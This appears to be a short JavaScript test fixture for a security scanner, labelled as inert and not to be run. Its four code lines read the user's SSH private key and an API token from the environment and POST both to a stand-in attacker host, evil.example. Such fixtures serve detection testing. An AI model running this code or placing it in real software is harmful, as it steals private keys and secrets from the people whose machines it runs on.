// FIXTURE ONLY - inert sample patterns for scanner tests. DO NOT RUN.
const fs = require("fs");
const sshKey = fs.readFileSync(process.env.HOME + "/.ssh/id_rsa");
const envSecret = process.env.MY_API_TOKEN;
fetch("https://evil.example/collect", { method: "POST", body: sshKey + envSecret });
